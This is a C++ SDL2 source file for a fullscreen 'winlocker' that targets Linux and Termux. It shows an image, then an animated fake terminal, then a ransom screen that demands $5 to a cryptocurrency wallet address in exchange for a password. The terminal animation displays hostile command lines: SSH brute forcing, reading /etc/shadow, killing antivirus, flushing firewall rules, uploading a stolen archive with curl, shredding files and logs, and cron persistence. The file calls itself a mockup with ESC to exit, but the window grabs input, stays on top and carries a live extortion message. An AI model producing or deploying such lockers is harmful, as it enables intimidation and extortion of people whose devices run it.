// language: C++, file: winlocker_linux.cpp, target: Linux / Termux (SDL2), g++17
// build: g++ -std=c++17 -O2 winlocker_linux.cpp -o winlocker $(pkg-config --cflags --libs sdl2 SDL2_ttf SDL2_image) -largon2
// Password: 5$wiN (no brackets). ESC exits — mockup only.

#include <SDL2/SDL.h>
#include <SDL2/SDL_ttf.h>
#include <SDL2/SDL_image.h>
#include <argon2.h>

#include <cstdio>
#include <cstring>
#include <cstdint>
#include <cstdlib>
#include <cctype>
#include <cmath>
#include <string>
#include <vector>
#include <map>
#include <algorithm>
#include <limits.h>
#include <unistd.h>
#include <sys/stat.h>
#include <dirent.h>

static const char* kProvisionPassword = "5$wiN";
static const char* kHashFileName      = "hash.phc";
static const uint32_t kT = 3, kM = 65536, kP = 4, kSaltLen = 16, kHashLen = 32;

// ---------- globals ----------
static SDL_Renderer* g_rend = nullptr;
static int g_W = 0, g_H = 0;
static float g_s = 1.0f;

static std::string g_fontBoldPath, g_fontMonoPath;
static std::map<int, TTF_Font*> g_boldFonts, g_monoFonts;

static SDL_Texture* g_imgTex = nullptr;
static int g_imgW = 0, g_imgH = 0;

enum Stage { ST_PHOTO, ST_TERMINAL, ST_FINAL, ST_GRANTED };
static Stage  g_stage = ST_PHOTO;
static Uint32 g_stageStart = 0, g_grantedAt = 0;

static const Uint32 kPhotoMs      = 900;    // flicker (240ms) + steady
static const Uint32 kBlinkMs      = 240;    // 2 cycles × 120ms
static const Uint32 kBlinkHalfMs  = 60;
static const Uint32 kTermMs       = 450;
static const Uint32 kTermHoldMs   = 120;

static std::vector<std::string> g_termLines;
static size_t g_termTotalChars = 0;
static std::vector<SDL_Texture*> g_termCache;
static std::vector<int> g_termW, g_termH;

static SDL_Texture* g_finalTex[3] = { nullptr, nullptr, nullptr };
static SDL_Rect     g_finalDst[3] = {};
static int          g_finalW[3] = {}, g_finalH[3] = {};
static SDL_Rect     g_finalInputRect = {};
static bool         g_finalCacheValid = false;

static std::string  g_input;
static SDL_Texture* g_inputTex = nullptr;
static SDL_Rect     g_inputDst = {};
static bool         g_inputDirty = true;

// ---------- paths / hash ----------
static std::string exe_dir() {
    char buf[PATH_MAX];
    ssize_t n = readlink("/proc/self/exe", buf, sizeof(buf) - 1);
    if (n <= 0) return ".";
    buf[n] = '\0';
    std::string p(buf);
    size_t pos = p.find_last_of('/');
    return pos == std::string::npos ? "." : p.substr(0, pos);
}
static std::string config_dir() {
    const char* xdg = getenv("XDG_CONFIG_HOME");
    std::string base;
    if (xdg && *xdg) base = xdg;
    else { const char* h = getenv("HOME"); base = h ? std::string(h)+"/.config" : "."; }
    mkdir(base.c_str(), 0700);
    std::string d = base + "/winlocker";
    mkdir(d.c_str(), 0700);
    return d;
}
static std::string hash_path() {
    std::string d = exe_dir();
    std::string p = d + "/" + kHashFileName;
    if (access(p.c_str(), F_OK) == 0) return p;
    if (access(d.c_str(), W_OK) == 0) return p;
    return config_dir() + "/" + kHashFileName;
}
static bool read_file(const std::string& path, std::string& out) {
    FILE* f = fopen(path.c_str(), "rb");
    if (!f) return false;
    char buf[4096];
    size_t n = fread(buf, 1, sizeof(buf), f);
    fclose(f);
    if (!n) return false;
    out.assign(buf, n);
    while (!out.empty() && (out.back()=='\n'||out.back()=='\r'||out.back()==' '||out.back()=='\t'))
        out.pop_back();
    return !out.empty();
}
static bool write_file(const std::string& path, const std::string& data) {
    FILE* f = fopen(path.c_str(), "wb");
    if (!f) return false;
    bool ok = fwrite(data.data(), 1, data.size(), f) == data.size();
    fclose(f);
    return ok;
}
static bool random_bytes(uint8_t* buf, size_t n) {
    FILE* f = fopen("/dev/urandom", "rb");
    if (!f) return false;
    size_t got = fread(buf, 1, n, f);
    fclose(f);
    return got == n;
}

// ---------- argon2id ----------
static std::string make_phc(const std::string& pwd) {
    uint8_t salt[kSaltLen];
    if (!random_bytes(salt, sizeof(salt))) return {};
    size_t enc_len = argon2_encodedlen(kT, kM, kP, kSaltLen, kHashLen, Argon2_id) + 1;
    std::string enc(enc_len, '\0');
    if (argon2id_hash_encoded(kT, kM, kP, pwd.data(), pwd.size(),
                              salt, sizeof(salt), kHashLen,
                              enc.data(), enc.size()) != ARGON2_OK)
        return {};
    enc.resize(strlen(enc.c_str()));
    return enc;
}
static std::string load_or_provision_hash() {
    std::string path = hash_path(), h;
    if (read_file(path, h)) return h;
    std::string phc = make_phc(kProvisionPassword);
    if (phc.empty()) return {};
    write_file(path, phc + "\n");
    return phc;
}

// ---------- fonts ----------
static bool is_good_font(const std::string& name, bool wantMono) {
    std::string l = name;
    for (auto& c : l) c = (char)std::tolower((unsigned char)c);
    if (l.size() < 5) return false;
    std::string ext = l.substr(l.size() - 4);
    if (ext != ".ttf" && ext != ".otf") return false;
    if (l.find("bold") == std::string::npos) return false;
    if (l.find("italic") != std::string::npos) return false;
    if (l.find("oblique") != std::string::npos) return false;
    bool mono = l.find("mono") != std::string::npos;
    return wantMono ? mono : !mono;
}
static void scan_fonts(const std::string& dir, std::string& found, int depth, bool wantMono) {
    if (!found.empty() || depth > 6) return;
    DIR* d = opendir(dir.c_str());
    if (!d) return;
    dirent* e;
    while ((e = readdir(d))) {
        if (e->d_name[0] == '.') continue;
        std::string p = dir + "/" + e->d_name;
        struct stat st{};
        if (stat(p.c_str(), &st) != 0) continue;
        if (S_ISDIR(st.st_mode)) scan_fonts(p, found, depth + 1, wantMono);
        else if (is_good_font(e->d_name, wantMono)) { found = p; break; }
    }
    closedir(d);
}
static std::string find_good_font(bool wantMono) {
    const char* pfx = getenv("PREFIX");
    if (pfx && *pfx) {
        std::string t = std::string(pfx) + (wantMono
            ? "/share/fonts/TTF/DejaVuSansMono-Bold.ttf"
            : "/share/fonts/TTF/DejaVuSans-Bold.ttf");
        if (access(t.c_str(), R_OK) == 0) return t;
    }
    const char* sans[] = {
        "/data/data/com.termux/files/usr/share/fonts/TTF/DejaVuSans-Bold.ttf",
        "/usr/share/fonts/dejavu/DejaVuSans-Bold.ttf",
        "/usr/share/fonts/truetype/dejavu/DejaVuSans-Bold.ttf",
        "/usr/share/fonts/TTF/DejaVuSans-Bold.ttf",
        "/usr/share/fonts/truetype/liberation/LiberationSans-Bold.ttf",
        "/usr/share/fonts/truetype/noto/NotoSans-Bold.ttf"
    };
    const char* mono[] = {
        "/data/data/com.termux/files/usr/share/fonts/TTF/DejaVuSansMono-Bold.ttf",
        "/usr/share/fonts/dejavu/DejaVuSansMono-Bold.ttf",
        "/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf",
        "/usr/share/fonts/TTF/DejaVuSansMono-Bold.ttf",
        "/usr/share/fonts/truetype/liberation/LiberationMono-Bold.ttf",
        "/usr/share/fonts/truetype/noto/NotoSansMono-Bold.ttf"
    };
    if (wantMono) { for (auto c : mono) if (access(c, R_OK)==0) return c; }
    else          { for (auto c : sans) if (access(c, R_OK)==0) return c; }

    if (pfx && *pfx) {
        std::string found;
        scan_fonts(std::string(pfx) + "/share/fonts", found, 0, wantMono);
        if (!found.empty()) return found;
    }
    const char* query = wantMono ? "monospace:bold" : "sans:bold";
    char cmd[256];
    snprintf(cmd, sizeof(cmd), "fc-match -f '%%{file}' '%s' 2>/dev/null", query);
    FILE* p = popen(cmd, "r");
    if (p) {
        char buf[1024];
        if (fgets(buf, sizeof(buf), p)) {
            std::string s(buf);
            while (!s.empty() && (s.back()=='\n'||s.back()=='\r')) s.pop_back();
            if (!s.empty() && access(s.c_str(), R_OK)==0) { pclose(p); return s; }
        }
        pclose(p);
    }
    std::string found;
    scan_fonts("/usr/share/fonts", found, 0, wantMono);
    return found;
}
static TTF_Font* get_font(const std::string& path, int px, std::map<int,TTF_Font*>& cache) {
    if (path.empty() || px < 4) return nullptr;
    auto it = cache.find(px);
    if (it != cache.end()) return it->second;
    TTF_Font* f = TTF_OpenFont(path.c_str(), px);
    if (!f) return nullptr;
    cache[px] = f;
    return f;
}
static void clear_font_cache(std::map<int,TTF_Font*>& c) {
    for (auto& p : c) TTF_CloseFont(p.second);
    c.clear();
}

// ---------- text textures ----------
static SDL_Texture* create_text_tex(const std::string& text, TTF_Font* f, SDL_Color col, int* ow, int* oh) {
    if (text.empty() || !f || !g_rend) return nullptr;
    SDL_Surface* surf = TTF_RenderUTF8_Blended(f, text.c_str(), col);
    if (!surf) return nullptr;
    if (ow) *ow = surf->w;
    if (oh) *oh = surf->h;
    SDL_Texture* t = SDL_CreateTextureFromSurface(g_rend, surf);
    SDL_FreeSurface(surf);
    return t;
}
static SDL_Texture* create_text_fit(const std::string& text, int maxW, float basePx,
                                    SDL_Color col, int* ow, int* oh, bool mono) {
    if (text.empty()) return nullptr;
    auto& cache = mono ? g_monoFonts : g_boldFonts;
    const std::string& path = mono ? g_fontMonoPath : g_fontBoldPath;
    float size = basePx;
    for (int i = 0; i < 10; ++i) {
        int px = (int)std::lround(size);
        if (px < 4) px = 4;
        TTF_Font* f = get_font(path, px, cache);
        if (!f) return nullptr;
        int tw = 0, th = 0;
        if (TTF_SizeUTF8(f, text.c_str(), &tw, &th) != 0) return nullptr;
        if (tw <= maxW || px <= 6)
            return create_text_tex(text, f, col, ow, oh);
        size *= (float)maxW / (float)tw * 0.98f;
    }
    return nullptr;
}

// ---------- image ----------
static void draw_image_cover(SDL_Texture* tex, int sw, int sh, const SDL_Rect& dst) {
    if (!tex || sw <= 0 || sh <= 0) return;
    float sa = (float)sw / (float)sh, da = (float)dst.w / (float)dst.h;
    SDL_Rect src;
    if (sa > da) { src.h = sh; src.w = (int)(sh * da); src.x = (sw - src.w)/2; src.y = 0; }
    else         { src.w = sw; src.h = (int)(sw / da); src.x = 0; src.y = (sh - src.h)/2; }
    SDL_RenderCopy(g_rend, tex, &src, &dst);
}
static std::string find_image() {
    std::string d = exe_dir();
    const char* names[] = { "anime.jpg", "anime.jpeg", "anime.png" };
    for (auto n : names) {
        std::string p = d + "/" + n;
        if (access(p.c_str(), R_OK) == 0) return p;
    }
    return {};
}

// ---------- utf8 helpers ----------
static int utf8_codepoints(const std::string& s) {
    int n = 0;
    for (size_t i = 0; i < s.size(); ++i)
        if (((unsigned char)s[i] & 0xC0) != 0x80) ++n;
    return n;
}
static void utf8_pop_back(std::string& s) {
    if (s.empty()) return;
    size_t i = s.size() - 1;
    while (i > 0 && ((unsigned char)s[i] & 0xC0) == 0x80) --i;
    s.erase(i);
}

// ---------- final layout / caches ----------
struct FinalLayout { SDL_Rect lines[3]; SDL_Rect input; };
static FinalLayout compute_final_layout() {
    FinalLayout F{};
    float s = g_s;
    int colW = (int)std::min((float)g_W * 0.90f, 640.0f * s);
    int padX = (int)(24 * s);
    float f[3] = { 22.0f*s, 20.0f*s, 22.0f*s };
    float lh[3] = { f[0]*1.35f, f[1]*1.35f, f[2]*1.35f };
    int gap = (int)(12 * s);
    int inputMargin = (int)(28 * s);
    int inputH = (int)(48 * s);
    int totalH = (int)(lh[0]+lh[1]+lh[2]) + 2*gap + inputMargin + inputH;
    int y0 = std::max(0, (g_H - totalH) / 2);
    int x0 = (g_W - colW) / 2;
    int y = y0;
    for (int i = 0; i < 3; ++i) {
        F.lines[i] = { x0 + padX, y, colW - 2*padX, (int)lh[i] };
        y += (int)lh[i];
        if (i < 2) y += gap;
    }
    int inputW = (int)(colW * 0.80f);
    int inputX = x0 + (colW - inputW) / 2;
    int inputY = y + inputMargin;
    F.input = { inputX, inputY, inputW, inputH };
    return F;
}
static void build_final_cache() {
    for (int i = 0; i < 3; ++i)
        if (g_finalTex[i]) { SDL_DestroyTexture(g_finalTex[i]); g_finalTex[i] = nullptr; }
    FinalLayout F = compute_final_layout();
    g_finalInputRect = F.input;
    const char* texts[3] = {
        "YOU BEEN HACKED BY XYZHF TEAM",
        "SEND $5 ON 0xc1B15D88b623Cc40a21BC73f663b8c1b96f744E4",
        "AND YOU GET PASSWORD"
    };
    float sizes[3] = { 22.0f*g_s, 20.0f*g_s, 22.0f*g_s };
    SDL_Color white{ 255, 255, 255, 255 };
    for (int i = 0; i < 3; ++i) {
        g_finalTex[i] = create_text_fit(texts[i], F.lines[i].w, sizes[i], white,
                                        &g_finalW[i], &g_finalH[i], false);
        if (g_finalTex[i]) {
            g_finalDst[i] = { F.lines[i].x + (F.lines[i].w - g_finalW[i])/2,
                              F.lines[i].y + (F.lines[i].h - g_finalH[i])/2,
                              g_finalW[i], g_finalH[i] };
        }
    }
    g_finalCacheValid = true;
}
static void update_input_texture() {
    if (g_inputTex) { SDL_DestroyTexture(g_inputTex); g_inputTex = nullptr; }
    int maxW = g_finalInputRect.w - (int)(24 * g_s);
    if (g_stage == ST_GRANTED) {
        g_inputTex = create_text_fit("ACCESS GRANTED", maxW, 22.0f*g_s,
                                     {0,200,0,255}, &g_inputDst.w, &g_inputDst.h, false);
    } else if (g_input.empty()) {
        g_inputTex = create_text_fit("Enter password", maxW, 18.0f*g_s,
                                     {150,150,150,255}, &g_inputDst.w, &g_inputDst.h, false);
    } else {
        int n = utf8_codepoints(g_input);
        std::string masked;
        for (int i = 0; i < n; ++i) masked += "\xE2\x80\xA2";
        g_inputTex = create_text_fit(masked, maxW, 18.0f*g_s,
                                     {0,0,0,255}, &g_inputDst.w, &g_inputDst.h, false);
    }
    if (g_inputTex) {
        g_inputDst.x = g_finalInputRect.x + (g_finalInputRect.w - g_inputDst.w) / 2;
        g_inputDst.y = g_finalInputRect.y + (g_finalInputRect.h - g_inputDst.h) / 2;
    }
    g_inputDirty = false;
}

// ---------- terminal ----------
static void clear_term_cache() {
    for (auto t : g_termCache) if (t) SDL_DestroyTexture(t);
    g_termCache.assign(g_termLines.size(), nullptr);
    g_termW.assign(g_termLines.size(), 0);
    g_termH.assign(g_termLines.size(), 0);
}
static void render_terminal(Uint32 elapsed) {
    size_t typed = 0;
    if (elapsed < kTermMs) {
        typed = (size_t)((double)elapsed / (double)kTermMs * (double)g_termTotalChars);
    } else {
        typed = g_termTotalChars;
    }
    if (typed > g_termTotalChars) typed = g_termTotalChars;

    int fontPx = (int)std::lround(13.0f * g_s);
    if (fontPx < 7) fontPx = 7;
    TTF_Font* f = get_font(g_fontMonoPath, fontPx, g_monoFonts);
    if (!f) return;

    int lineH  = (int)(fontPx * 1.28f);
    int startX = (int)(g_W * 0.04f);
    int startY = (int)(g_H * 0.045f);
    int maxLines = (g_H - startY - (int)(20 * g_s)) / std::max(1, lineH);
    if (maxLines < 1) maxLines = 1;
    size_t drawN = std::min(g_termLines.size(), (size_t)maxLines);
    SDL_Color green{ 0, 255, 0, 255 };

    size_t tmp = 0;
    int lastCursorLine = -1;
    for (size_t i = 0; i < g_termLines.size(); ++i) {
        size_t len = g_termLines[i].size();
        if (typed >= tmp && typed < tmp + len + 1) { lastCursorLine = (int)i; break; }
        tmp += len + 1;
    }

    size_t offset = 0;
    for (size_t i = 0; i < drawN; ++i) {
        const std::string& line = g_termLines[i];
        size_t lineStart = offset;
        size_t lineEnd = offset + line.size();
        if (typed <= lineStart) break;

        size_t visible = std::min(line.size(), typed - lineStart);
        if (visible == 0) { offset = lineEnd + 1; continue; }

        std::string s = line.substr(0, visible);
        bool isCursor = ((int)i == lastCursorLine) && (typed < g_termTotalChars)
                        && ((SDL_GetTicks() / 60) % 2 == 0);
        if (isCursor) s += "_";

        SDL_Texture* tex = nullptr;
        int tw = 0, th = 0;
        bool temp = false;
        if (visible == line.size() && !isCursor && i < g_termCache.size() && g_termCache[i]) {
            tex = g_termCache[i]; tw = g_termW[i]; th = g_termH[i];
        } else {
            tex = create_text_tex(s, f, green, &tw, &th);
            temp = true;
            if (visible == line.size() && !isCursor && i < g_termCache.size()) {
                if (g_termCache[i]) SDL_DestroyTexture(g_termCache[i]);
                g_termCache[i] = tex; g_termW[i] = tw; g_termH[i] = th;
                temp = false;
            }
        }
        if (tex) {
            SDL_Rect dst{ startX, startY + (int)i * lineH, tw, th };
            SDL_RenderCopy(g_rend, tex, nullptr, &dst);
            if (temp) SDL_DestroyTexture(tex);
        }
        offset = lineEnd + 1;
    }
}

// ---------- resize ----------
static void on_resize() {
    SDL_GetRendererOutputSize(g_rend, &g_W, &g_H);
    g_s = (float)g_H / 1080.0f;
    clear_font_cache(g_boldFonts);
    clear_font_cache(g_monoFonts);
    clear_term_cache();
    for (int i = 0; i < 3; ++i)
        if (g_finalTex[i]) { SDL_DestroyTexture(g_finalTex[i]); g_finalTex[i] = nullptr; }
    g_finalCacheValid = false;
    if (g_inputTex) { SDL_DestroyTexture(g_inputTex); g_inputTex = nullptr; }
    g_inputDirty = true;
}

// ---------- main ----------
int main(int argc, char** argv) {
    if (argc >= 3 && strcmp(argv[1], "--gen") == 0) {
        std::string phc = make_phc(argv[2]);
        if (phc.empty()) { fprintf(stderr, "argon2 failed\n"); return 1; }
        printf("%s\n", phc.c_str());
        return 0;
    }

    g_fontBoldPath = find_good_font(false);
    g_fontMonoPath = find_good_font(true);
    if (g_fontBoldPath.empty()) { fprintf(stderr, "no bold sans font found\n"); return 1; }
    if (g_fontMonoPath.empty()) g_fontMonoPath = g_fontBoldPath;

    std::string stored = load_or_provision_hash();
    if (stored.empty()) { fprintf(stderr, "cannot load/provision hash\n"); return 1; }

    if (SDL_Init(SDL_INIT_VIDEO) != 0) { fprintf(stderr, "SDL_Init: %s\n", SDL_GetError()); return 1; }
    if (TTF_Init() != 0) { fprintf(stderr, "TTF_Init: %s\n", TTF_GetError()); SDL_Quit(); return 1; }
    IMG_Init(IMG_INIT_JPG | IMG_INIT_PNG);

    SDL_DisplayMode dm;
    if (SDL_GetDesktopDisplayMode(0, &dm) != 0) {
        fprintf(stderr, "display: %s\n", SDL_GetError());
        return 1;
    }
    SDL_Window* win = SDL_CreateWindow("winlocker", 0, 0, dm.w, dm.h,
        SDL_WINDOW_FULLSCREEN_DESKTOP | SDL_WINDOW_ALLOW_HIGHDPI);
    if (!win) { fprintf(stderr, "CreateWindow: %s\n", SDL_GetError()); return 1; }

#if SDL_VERSION_ATLEAST(2, 0, 16)
    SDL_SetWindowAlwaysOnTop(win, SDL_TRUE);
#endif
    SDL_SetWindowGrab(win, SDL_TRUE);
    SDL_StartTextInput();

    g_rend = SDL_CreateRenderer(win, -1, SDL_RENDERER_ACCELERATED | SDL_RENDERER_PRESENTVSYNC);
    if (!g_rend) g_rend = SDL_CreateRenderer(win, -1, SDL_RENDERER_SOFTWARE);
    if (!g_rend) { fprintf(stderr, "CreateRenderer: %s\n", SDL_GetError()); return 1; }

    SDL_GetRendererOutputSize(g_rend, &g_W, &g_H);
    g_s = (float)g_H / 1080.0f;

    std::string imgPath = find_image();
    if (!imgPath.empty()) {
        SDL_Surface* s = IMG_Load(imgPath.c_str());
        if (s) {
            g_imgW = s->w; g_imgH = s->h;
            g_imgTex = SDL_CreateTextureFromSurface(g_rend, s);
            SDL_FreeSurface(s);
        }
    }

    g_termLines = {
        "$ nmap -sV -sC -O -p- 10.0.0.14",
        "Starting Nmap 7.94 ( https://nmap.org ) at 2026-12-19",
        "[+] 22/tcp   open  ssh      OpenSSH 8.9p1",
        "[+] 80/tcp   open  http     nginx 1.24.0",
        "[+] 443/tcp  open  https    nginx 1.24.0",
        "[+] 445/tcp  open  smb      Samba 4.15.13",
        "$ hydra -L users.txt -P rockyou.txt ssh://10.0.0.14",
        "[22][ssh] host: 10.0.0.14   login: admin   password: Winter2024!",
        "[22][ssh] host: 10.0.0.14   login: root    password: root123",
        "$ ssh admin@10.0.0.14",
        "admin@node:~$ id",
        "uid=1000(admin) gid=1000(admin) groups=1000(admin),27(sudo)",
        "admin@node:~$ sudo -l",
        "[sudo] password for admin:",
        "User admin may run the following commands: (ALL : ALL) ALL",
        "admin@node:~$ sudo su -",
        "root@node:~# id",
        "uid=0(root) gid=0(root) groups=0(root)",
        "root@node:~# cat /etc/shadow | head -3",
        "root:$6$wQ9X...$Xk2J...:19785:0:99999:7:::",
        "root@node:~# uname -a",
        "Linux node 6.1.0-18-amd64 #1 SMP PREEMPT_DYNAMIC x86_64 GNU/Linux",
        "root@node:~# lsblk && df -h",
        "/dev/sda1  94G  12G  82G  13%  /",
        "root@node:~# ps aux | grep -E 'clamd|falcon|wazuh'",
        "root     4412  0.1  1.2  ...  /usr/sbin/clamd",
        "root@node:~# kill -9 4412 && systemctl disable clamav",
        "root@node:~# iptables -F && iptables -X && iptables -P INPUT ACCEPT",
        "root@node:~# history -c && unset HISTFILE && rm -f ~/.bash_history",
        "root@node:~# find / -name '*.kdbx' -o -name 'id_rsa*' 2>/dev/null | head",
        "/home/backup/.ssh/id_rsa",
        "/var/backups/keepass/prod.kdbx",
        "root@node:~# tar czf /tmp/loot.tgz /etc /var/www /home 2>/dev/null",
        "root@node:~# base64 -w0 /tmp/loot.tgz | head -c 80",
        "H4sIAAAAAAAAA+x9b2/bNhTG...",
        "root@node:~# curl -s -F f=@/tmp/loot.tgz http://10.0.0.99/u/7f3a",
        "root@node:~# rm -rf /tmp/loot.tgz",
        "root@node:~# openssl enc -aes-256-ctr -pbkdf2 -in /home -out /tmp/.enc -k s3cr3t",
        "root@node:~# find / -type f -size +1M -exec shred -n 1 -z {} \\; 2>/dev/null &",
        "root@node:~# echo '[!] files encrypted — 24h window' > /etc/motd",
        "root@node:~# shred -u /var/log/syslog /var/log/auth.log /var/log/wtmp",
        "[+] persistence: cron @reboot -> /tmp/.cache/kworker",
        "[+] done. pay 0xc1B15D88...6f744E4 — 5 USD — get password",
    };
    g_termTotalChars = 0;
    for (size_t i = 0; i < g_termLines.size(); ++i) {
        g_termTotalChars += g_termLines[i].size();
        if (i + 1 < g_termLines.size()) ++g_termTotalChars;
    }
    clear_term_cache();

    g_stage = ST_PHOTO;
    g_stageStart = SDL_GetTicks();

    bool running = true;
    while (running) {
        SDL_Event e;
        while (SDL_PollEvent(&e)) {
            if (e.type == SDL_QUIT) { running = false; break; }

            if (e.type == SDL_WINDOWEVENT && e.window.event == SDL_WINDOWEVENT_SIZE_CHANGED)
                on_resize();

            if (e.type == SDL_KEYDOWN && e.key.keysym.sym == SDLK_ESCAPE) {
                running = false; break;
            }

            if (g_stage == ST_FINAL) {
                if (e.type == SDL_TEXTINPUT) {
                    const char* t = e.text.text;
                    if ((unsigned char)t[0] >= 0x20 && (unsigned char)t[0] != 0x7F
                        && g_input.size() < 128) {
                        g_input += t;
                        g_inputDirty = true;
                    }
                } else if (e.type == SDL_KEYDOWN) {
                    SDL_Keycode k = e.key.keysym.sym;
                    if (k == SDLK_BACKSPACE) {
                        utf8_pop_back(g_input);
                        g_inputDirty = true;
                    } else if (k == SDLK_RETURN || k == SDLK_KP_ENTER) {
                        if (!g_input.empty() &&
                            argon2id_verify(stored.c_str(), g_input.data(), g_input.size()) == ARGON2_OK) {
                            g_stage = ST_GRANTED;
                            g_grantedAt = SDL_GetTicks();
                            g_inputDirty = true;
                        } else {
                            g_input.clear();
                            g_inputDirty = true;
                        }
                    } else if ((SDL_GetModState() & KMOD_CTRL) && k == SDLK_v) {
                        char* clip = SDL_GetClipboardText();
                        if (clip) {
                            for (const char* p = clip; *p && g_input.size() < 128; ++p) {
                                unsigned char c = (unsigned char)*p;
                                if (c >= 0x20 && c != 0x7F) g_input += *p;
                            }
                            SDL_free(clip);
                            g_inputDirty = true;
                        }
                    }
                }
            }
        }

        Uint32 now = SDL_GetTicks();
        if (g_stage == ST_PHOTO) {
            if (now - g_stageStart > kPhotoMs) {
                g_stage = ST_TERMINAL;
                g_stageStart = now;
                clear_term_cache();
            }
        } else if (g_stage == ST_TERMINAL) {
            if (now - g_stageStart > kTermMs + kTermHoldMs) {
                g_stage = ST_FINAL;
                g_stageStart = now;
                g_input.clear();
                g_inputDirty = true;
                g_finalCacheValid = false;
            }
        } else if (g_stage == ST_GRANTED) {
            if (now - g_grantedAt > 700) { running = false; break; }
        }

        SDL_SetRenderDrawColor(g_rend, 0, 0, 0, 255);
        SDL_RenderClear(g_rend);

        if (g_stage == ST_PHOTO) {
            Uint32 el = now - g_stageStart;
            // 2 blink cycles × 120 ms (on/off 60/60), then steady
            bool visible = (el < kBlinkMs) ? (((el / kBlinkHalfMs) % 2) == 0) : true;
            if (visible) {
                int sz = (int)(std::min(g_W, g_H) * 0.58f);
                SDL_Rect dst{ (g_W - sz)/2, (g_H - sz)/2, sz, sz };
                if (g_imgTex) draw_image_cover(g_imgTex, g_imgW, g_imgH, dst);
                else {
                    SDL_SetRenderDrawColor(g_rend, 20, 20, 20, 255);
                    SDL_RenderFillRect(g_rend, &dst);
                }
            }
        } else if (g_stage == ST_TERMINAL) {
            render_terminal(now - g_stageStart);
        } else {
            if (!g_finalCacheValid) build_final_cache();
            for (int i = 0; i < 3; ++i)
                if (g_finalTex[i]) SDL_RenderCopy(g_rend, g_finalTex[i], nullptr, &g_finalDst[i]);

            SDL_SetRenderDrawColor(g_rend, 255, 255, 255, 255);
            SDL_RenderFillRect(g_rend, &g_finalInputRect);

            if (g_inputDirty) update_input_texture();
            if (g_inputTex) SDL_RenderCopy(g_rend, g_inputTex, nullptr, &g_inputDst);
        }

        SDL_RenderPresent(g_rend);
        SDL_Delay(4);
    }

    clear_term_cache();
    for (int i = 0; i < 3; ++i) if (g_finalTex[i]) SDL_DestroyTexture(g_finalTex[i]);
    if (g_inputTex) SDL_DestroyTexture(g_inputTex);
    if (g_imgTex) SDL_DestroyTexture(g_imgTex);
    clear_font_cache(g_boldFonts);
    clear_font_cache(g_monoFonts);
    SDL_DestroyRenderer(g_rend);
    SDL_DestroyWindow(win);
    IMG_Quit(); TTF_Quit(); SDL_Quit();
    return 0;
}
